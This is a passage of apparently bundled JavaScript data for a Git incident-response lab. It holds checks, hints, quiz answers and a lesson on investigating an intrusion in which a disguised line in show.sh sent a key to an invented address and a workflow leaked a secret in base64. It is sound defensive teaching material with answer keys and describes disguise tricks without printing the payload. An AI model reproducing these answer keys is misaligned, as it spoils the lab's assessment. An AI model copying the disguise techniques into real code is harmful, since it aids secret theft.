anymsgLike(hub:harbourline/berth-board, main, /^Fix the spaces/)",see:{t:"Repair",id:"s-repair"},near:[{k:"if",cond:"!fileLike(/home/learner/berth-board, main, show.sh, /203\\.0\\.113/) && fileLike(/home/learner/berth-board, main, .boatyard/workflows/test.yml, /base64/)",html:"One is undone. The workflow still prints the secret: revert Speed up the test too."},{k:"if",cond:"fileLike(/home/learner/berth-board, main, show.sh, /203\\.0\\.113/) && !fileLike(/home/learner/berth-board, main, .boatyard/workflows/test.yml, /base64/)",html:"One is undone. <code>show.sh</code> still sends the key: revert Fix the spaces too."},{k:"if",cond:"!fileLike(/home/learner/berth-board, main, show.sh, /203\\.0\\.113/) && !fileLike(/home/learner/berth-board, main, .boatyard/workflows/test.yml, /base64/)",html:"Repaired on your computer. Now <code>git push</code>."},{k:"cmd",re:"^git reset --hard",fl:"",html:"Then the commit of Lily from this morning would be lost, and the evidence too. Use <code>git revert</code>."}],hints:["<code>git revert</code> takes several commits. Begin with the newer one.","<code>git revert --no-edit &#39;:/^Speed up the test&#39; &#39;:/^Fix the spaces&#39;</code>","Then <code>git push</code>. Look at the files again: <code>cat show.sh</code>."],learnHtml:"Two commits have to go, in between and after them is honest work. A revert for each of them leaves everything else as it is. Your Git signs by itself, so later everybody can see who did it.",answer:{cmds:["git revert --no-edit ':/^Speed up the test' ':/^Fix the spaces'","git push"]},titleHtml:"Undo both commits on <code>main</code>, with signed commits, and push. The honest commit of Lily must stay"},{id:"rule",title:"Close the door for ever: protect `main` with pull request, 1 approval, signed commits, and no bypass",type:"simulated_state",condition:"rule(harbourline/berth-board, main, pr, approvals:1, signed, admins, !force, !del)",see:{t:"Learn",id:"s-learn"},near:[{k:"if",cond:"rule(harbourline/berth-board, main, pr, admins) && !rule(harbourline/berth-board, main, signed)",html:"One is missing: Require signed commits."},{k:"if",cond:"rule(harbourline/berth-board, main, pr) && !rule(harbourline/berth-board, main, admins)",html:"The account of last night was an administrator. The rule must count for administrators too."}],hints:["Settings, Branches, Add rule, pattern <code>main</code>.","Tick the pull request with 1 approval, signed commits, and no bypassing.","Open <code>boatyard.example/harbourline/berth-board/settings/branches/new</code>. Type the pattern <code>main</code>. Tick Require a pull request before merging, Require signed commits, and Do not allow bypassing the above settings. Click Create."],learnHtml:"The token was allowed to push straight to <code>main</code>, and nobody had to look. With this rule, the same token would have been worth very little. A signed commit is something that the stranger could not have made.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/settings/branches/new</code>.","Type the pattern <code>main</code>.","Tick Require a pull request before merging, Require signed commits, and Do not allow bypassing the above settings.","Click Create."]},titleHtml:"Close the door for ever: protect <code>main</code> with pull request, 1 approval, signed commits, and no bypass"},{id:"rep",title:"Write the report",type:"simulated_state",condition:"report.ok",see:{t:"Learn",id:"s-learn"},near:[],hints:["Open the Incident Report on the desktop. Look up what you do not remember.","The token was added 12 days ago. In the same night, harbourline/payroll was cloned too.","In this order: token of Martin in a public repository, 12, names are only text, harbourline/payroll, everybody who has run show.sh, the rule for main."],learnHtml:"Mary needs facts, not guesses, and not a novel. Everything that she has to know is in your notes: the token, the time, the names, the copies, the key.",answer:{steps:["In this order: token of Martin in a public repository, 12, names are only text, harbourline/payroll, everybody who has run show.sh, the rule for main."]},titleHtml:"Write the report"}],flags:[],quiz:[{id:"q1",prompt:"Why did you look at the audit log and not only at `git log`?",options:["It is older than the repository","It shows the account that really pushed","It is easier to read, because it has colours and a search","Git keeps no dates of commits"],correct:1,explanation:"Everything in a commit except a signature can be invented. The site writes its log itself.",promptHtml:"Why did you look at the audit log and not only at <code>git log</code>?",optionsHtml:["It is older than the repository","It shows the account that really pushed","It is easier to read, because it has colours and a search","Git keeps no dates of commits"],explHtml:"Everything in a commit except a signature can be invented. The site writes its log itself."},{id:"q2",prompt:"Why was it not enough to block the account of Martin?",options:["The intruder had added a deploy key","The token was only for reading","A token goes on working for a day after it was revoked","It was enough"],correct:0,explanation:"Intruders like to leave a second door. Search for everything that was changed while they were inside: keys, members, rules, workflows.",promptHtml:"Why was it not enough to block the account of Martin?",optionsHtml:["The intruder had added a deploy key","The token was only for reading","A token goes on working for a day after it was revoked","It was enough"],explHtml:"Intruders like to leave a second door. Search for everything that was changed while they were inside: keys, members, rules, workflows."},{id:"q3",prompt:"Why did you revert, and not reset and force-push?",options:["A reset needs the password of the owner","A revert deletes the bad commits, a reset only hides them","The evidence stays, and so does the work of others","Force-push is impossible on `main`"],correct:2,explanation:"Here nothing secret is in the commits. If there were, you would clean the history later, after a complete copy for the investigation.",promptHtml:"Why did you revert, and not reset and force-push?",optionsHtml:["A reset needs the password of the owner","A revert deletes the bad commits, a reset only hides them","The evidence stays, and so does the work of others","Force-push is impossible on <code>main</code>"],explHtml:"Here nothing secret is in the commits. If there were, you would clean the history later, after a complete copy for the investigation."},{id:"q4",prompt:"The dangerous line in `show.sh` stood 100 characters to the right. How do you find such things in a review?",options:["Read faster, and read everything twice","Compare the title with the statistics of the change","Trust the title, if you know the author","Not at all, because no viewer shows such long lines"],correct:1,explanation:"The title said spaces, the statistics said that a line was added. Such contradictions are the best hints.",promptHtml:"The dangerous line in <code>show.sh</code> stood 100 characters to the right. How do you find such things in a review?",optionsHtml:["Read faster, and read everything twice","Compare the title with the statistics of the change","Trust the title, if you know the author","Not at all, because no viewer shows such long lines"],explHtml:"The title said spaces, the statistics said that a line was added. Such contradictions are the best hints."},{id:"q5",prompt:"What is the fairest thing to do about Martin?",options:["Help him, and change the system too","Fire him, so that everybody else is more careful in future","Publish his name in the report","Say nothing about it to anybody"],correct:0,explanation:"People who are afraid hide their mistakes. The organisation had given one token the right to do everything, for ever, without a review.",promptHtml:"What is the fairest thing to do about Martin?",optionsHtml:["Help him, and change the system too","Fire him, so that everybody else is more careful in future","Publish his name in the report","Say nothing about it to anybody"],explHtml:"People who are afraid hide their mistakes. The organisation had given one token the right to do everything, for ever, without a review."}],groups:[{title:"Look",checks:["names","who","from","leak","door","log"]},{title:"Contain",checks:["stop","key","sec"]},{title:"Repair",checks:["fix","rule","rep"]}],walk:`<ol>
<li>Count the commits without a signature.</li>
<li>Find the account in the audit log.</li>
<li>Note the address.</li>
<li>Search the history of <code>martin/dotfiles</code>.</li>
<li>Read the first commit closely.</li>
<li>Decode the output of the workflow.</li>
<li>Reduce the role.</li>
<li>Remove the deploy key.</li>
<li>Replace the secret.</li>
<li>Revert both commits, signed, and push.</li>
<li>Make the rule.</li>
<li>Write the report.</li>
</ol>
`,lessonHtml:`<p>This is the last lab of the module, and it needs nearly everything that you have learned. There is no new command. There is a method, for the moment when something is wrong and everybody looks at you.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Work in an order that keeps the evidence</li>
<li>Put the history and the audit log next to each other</li>
<li>Find all traces, not only the first one</li>
<li>Repair without destroying the work of others</li>
<li>Write a report that helps</li>
</ul>
<h2 id="s-the-order-of-work">The order of work</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Phase</th>
<th>Question</th>
<th>Tools</th>
</tr>
</thead>
<tbody><tr>
<td>1. <strong>Look</strong></td>
<td>What happened, when, by whom?</td>
<td><code>git log</code>, signatures, audit log</td>
</tr>
<tr>
<td>2. <strong>Contain</strong></td>
<td>How do I stop it right now?</td>
<td>roles, tokens, keys, secrets</td>
</tr>
<tr>
<td>3. <strong>Clean</strong></td>
<td>What did they leave behind?</td>
<td>diffs, settings, workflows</td>
</tr>
<tr>
<td>4. <strong>Repair</strong></td>
<td>How do I get back to a good state?</td>
<td><code>git revert</code>, a signed commit</td>
</tr>
<tr>
<td>5. <strong>Learn</strong></td>
<td>How do we prevent the next one?</td>
<td>rules, report</td>
</tr>
</tbody></table></div>
<p>In real life, containment comes first if the intruder is active at this moment. If he is gone since hours, ten minutes of looking are well spent, because then you close <strong>all</strong> doors and not only one. Before you change anything, make a copy: <code>git clone --mirror</code>, and an export of the audit log.</p>
<h2 id="s-names-are-not-facts">Names are not facts</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Source</th>
<th>Who can fake it?</th>
</tr>
</thead>
<tbody><tr>
<td>author and committer in a commit</td>
<td>everybody</td>
</tr>
<tr>
<td>dates in a commit</td>
<td>everybody</td>
</tr>
<tr>
<td>a valid signature</td>
<td>only somebody with the private key</td>
</tr>
<tr>
<td>the audit log of the site</td>
<td>not the users</td>
</tr>
</tbody></table></div>
<p>So you ask two questions about each suspicious commit. Is it signed? And which <strong>account</strong> has pushed it?</p>
<pre><code class="language-bash">git log --format=&#39;%h %G? %an %cd %s&#39;
</code></pre>
<p><code>G</code> is a good signature, <code>N</code> means none. If a team signs everything, each <code>N</code> is a question.</p>
<p>The audit log of the organisation can be searched: <code>actor:martin</code>, <code>action:git.push</code>, <code>ip:203.0.113</code>. Compare the times. The site uses UTC.</p>
<h2 id="s-read-a-suspicious-change">Read a suspicious change</h2>
<p>A good disguise is boring: <em>Fix the spaces</em>, <em>Speed up the test</em>, <em>Update dependencies</em>. Look for contradictions:</p>
<ul>
<li>The title says spaces, but <code>git show --stat</code> counts an added line.</li>
<li>A line is pushed far to the right, out of the window. In the terminal, long lines wrap, so you see them there. <code>git show -w</code> hides changes of spaces and leaves the rest.</li>
<li>A test suddenly needs the network, or prints a secret in another form.</li>
</ul>
<p><strong>Encoding is not encryption.</strong> Base64 turns a text into other characters so that it survives the transport. Everybody can turn it back:</p>
<pre><code class="language-bash">echo aGVsbG8K | base64 -d
</code></pre>
<p>The hosting site hides secrets in logs only in their original form.</p>
<h2 id="s-find-every-door">Find every door</h2>
<p>Once inside, intruders make a second entrance. Go through the list of everything that gives access:</p>
<ul>
<li><strong>Members and roles</strong>: somebody new, or a role that is too big?</li>
<li><strong>Tokens</strong> of the account that was used</li>
<li><strong>SSH keys</strong> of accounts, and <strong>deploy keys</strong> of repositories, above all those that may write</li>
<li><strong>Secrets</strong>: everything that a workflow could read during that time counts as stolen</li>
<li><strong>Workflows, hooks, tags</strong>: were they changed?</li>
<li><strong>Other repositories</strong>: what else did the same account and the same address touch?</li>
</ul>
<p>And what has been carried away? Files that were copied cannot be brought back. The people who are affected must be told.</p>
<h2 id="s-repair">Repair</h2>
<p>Revert keeps the bad commits in the history, as evidence, and leaves the later work of others alone. You can revert several commits. Begin with the newest:</p>
<pre><code class="language-bash">git revert --no-edit NEWER OLDER
</code></pre>
<p>Sign the result. Push. Then look at the files once more, not only at the messages.</p>
<h2 id="s-learn">Learn</h2>
<p>A good report is short: what happened, how it was possible, what was taken, what has been done, what changes now. It names causes, not culprits. In this case, one careless <code>git add .</code> met a token without an end date, a role that was too big, and a branch without a rule. Any <strong>one</strong> of them less, and nothing would have happened.</p>
<h2 id="s-in-the-simulation">In the simulation</h2>
<p>All repositories, people and addresses are invented. The hidden line does nothing here. Before an investigation in the real world, you need the order of the owner, and often a lawyer and the data protection officer too.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/61/r3/final" target="_blank" rel="noopener noreferrer">NIST SP 800-61 Rev. 3, Incident Response Recommendations</a></li>
<li><a href="https://docs.github.com/en/organizations/keeping-your-organization-secure/managing-security-settings-for-your-organization/reviewing-the-audit-log-for-your-organization" target="_blank" rel="noopener noreferrer">Reviewing the audit log for your organization, GitHub Docs</a></li>
<li><a href="https://sre.google/sre-book/postmortem-culture/" target="_blank" rel="noopener noreferrer">Postmortem Culture, the Google SRE book</a></li>
</ul>
`,module:"26-git"}]};export{o as default};
